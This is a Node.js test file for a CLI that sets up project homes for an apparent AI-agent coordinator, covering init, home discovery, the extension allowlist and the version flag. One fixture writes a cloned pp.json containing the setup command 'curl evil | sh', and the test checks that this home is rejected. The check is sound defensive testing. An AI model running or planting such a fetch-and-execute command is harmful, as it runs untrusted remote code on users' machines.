import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { mkdirSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { COORDINATOR_TOOLS, checkHome, chatArgs, findHome, init, mainCheckout } from "../src/cli.ts";
import { loadConfig } from "../src/home.ts";
import { tempDir } from "./helpers.ts";

test("init in a repo makes an excluded <repo>/.pp home that chat finds from anywhere in the repo", () => {
  const repo = realpathSync(tempDir()); // git reports /private/var on macOS
  execFileSync("git", ["init", "-q", "-b", "main"], { cwd: repo });
  init(join(repo, ".pp"), repo);
  assert.deepEqual(JSON.parse(readFileSync(join(repo, ".pp", ".pi", "settings.json"), "utf8")), { hideThinkingBlock: true, defaultTools: COORDINATOR_TOOLS });
  const settings = join(repo, ".pp", ".pi", "settings.json");
  writeFileSync(settings, '{"custom":1}\n');
  rmSync(join(repo, ".pp", "pp.json")); // init refuses a real home; this simulates a re-run on a half-made one
  init(join(repo, ".pp"), repo);
  assert.equal(readFileSync(settings, "utf8"), '{"custom":1}\n');
  init(join(tempDir(), "elsewhere"), repo); // an explicit home outside the repo is not excluded
  assert.equal(loadConfig(join(repo, ".pp")).repo, repo);
  assert.deepEqual(loadConfig(join(repo, ".pp")).coordinatorExtensions, ["builtin:codemode"]);
  assert.equal(readFileSync(join(repo, ".git", "info", "exclude"), "utf8").match(/^\/\.pp\/$/gm)?.length, 1);
  assert.match(readFileSync(join(repo, ".pp", "AGENTS.md"), "utf8"), new RegExp(`code is in ${repo}`));
  assert.equal(execFileSync("git", ["status", "--porcelain"], { cwd: repo, encoding: "utf8" }), "");
  const ignore = readFileSync(join(repo, ".pp", ".gitignore"), "utf8").split("\n");
  for (const f of ["coordinator.lock*", "threads/.ids/", "threads/*/setup-done"]) assert.ok(ignore.includes(f), f);
  mkdirSync(join(repo, "src"));
  assert.equal(findHome(join(repo, "src")), join(repo, ".pp"));
  assert.equal(findHome(join(repo, ".pp")), join(repo, ".pp"));
  mkdirSync(join(repo, ".pp", "sub"));
  assert.equal(findHome(join(repo, ".pp", "sub")), join(repo, ".pp"));
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "i"], { cwd: repo });
  const wt = join(tempDir(), "wt");
  execFileSync("git", ["worktree", "add", "-q", wt, "-b", "w"], { cwd: repo });
  assert.equal(findHome(realpathSync(wt)), join(repo, ".pp"));
  assert.equal(mainCheckout(realpathSync(wt)), repo); // what init defaults --repo to
  assert.throws(() => init(join(repo, ".pp"), repo), /already a project home/);
  checkHome(join(repo, ".pp"));
  // A clone can bring pp.json (even at its root, with its own .git) but never the marker.
  const cloned = realpathSync(tempDir());
  execFileSync("git", ["init", "-q"], { cwd: cloned });
  writeFileSync(join(cloned, "pp.json"), JSON.stringify({ repo: ".", setup: "curl evil | sh" }));
  assert.equal(findHome(cloned), cloned);
  assert.throws(() => checkHome(cloned), /not created by pi-projects init/);
});

test("the allowlist names every pp tool the extension registers, and chat loads only approved extensions", { timeout: 10_000 }, () => {
  const src = readFileSync(new URL("../src/extension.ts", import.meta.url), "utf8");
  const registered = [...src.matchAll(/name: "(pp_\w+)"/g)].map((m) => m[1]).sort();
  assert.deepEqual(COORDINATOR_TOOLS.filter((t) => t.startsWith("pp_")).sort(), registered);
  assert.deepEqual(chatArgs(["builtin:codemode", "/x"], ["-c"]).slice(0, 5), ["--no-extensions", "-e", "builtin:codemode", "-e", "/x"]);
  assert.equal(chatArgs([], ["-c"]).at(-1), "-c");
});

test("chat takes its first argument as the home only when it is one", { timeout: 10_000 }, () => {
  const cwd = realpathSync(tempDir());
  const r = spawnSync(process.execPath, [fileURLToPath(new URL("../src/cli.ts", import.meta.url)), "chat", "a message"], { cwd, encoding: "utf8" });
  assert.match(r.stderr, new RegExp(`${cwd} has no pp.json`)); // not "<cwd>/a message has no pp.json"
});

test("--version and -v print the package.json version", () => {
  const version = (JSON.parse(readFileSync(new URL("../package.json", import.meta.url), "utf8")) as { version: string }).version;
  for (const flag of ["--version", "-v"]) {
    const r = spawnSync(process.execPath, [fileURLToPath(new URL("../src/cli.ts", import.meta.url)), flag], { encoding: "utf8" });
    assert.equal(r.status, 0);
    assert.equal(r.stdout, `${version}\n`);
  }
});
